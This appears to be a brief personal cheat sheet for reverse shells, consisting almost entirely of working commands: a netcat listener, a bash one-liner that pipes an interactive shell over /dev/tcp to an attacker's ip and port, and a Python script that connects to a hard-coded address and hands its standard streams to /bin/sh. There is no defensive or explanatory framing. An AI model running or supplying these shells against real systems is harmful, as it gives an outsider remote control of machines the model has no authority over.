to accept a shall

```
nc -nvlp [port]
```

to create a shell

```
/bin/bash -i <& /dev/tcp/[ip]/[port] 0>&1
```

or

<img width="798" height="372" alt="image" src="https://github.com/user-attachments/assets/8ff7c7f2-9af2-4e94-a969-1ababa991c25" />

or

```
#import modules
import socket
import subprocess
import os

#create tcp socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

#connect to attackers machine at ip address on specified port
s.connect(("192.168.56.1", 7777))

#redirect standard input, output, and error to the socket
os.dup2(s.fileno(), 0)

os.dup2(s.fileno(), 1)

os.dup2(s.fileno(), 2)

#launch interactive shell
p = subprocess.call(["/bin/sh", "-i"])
```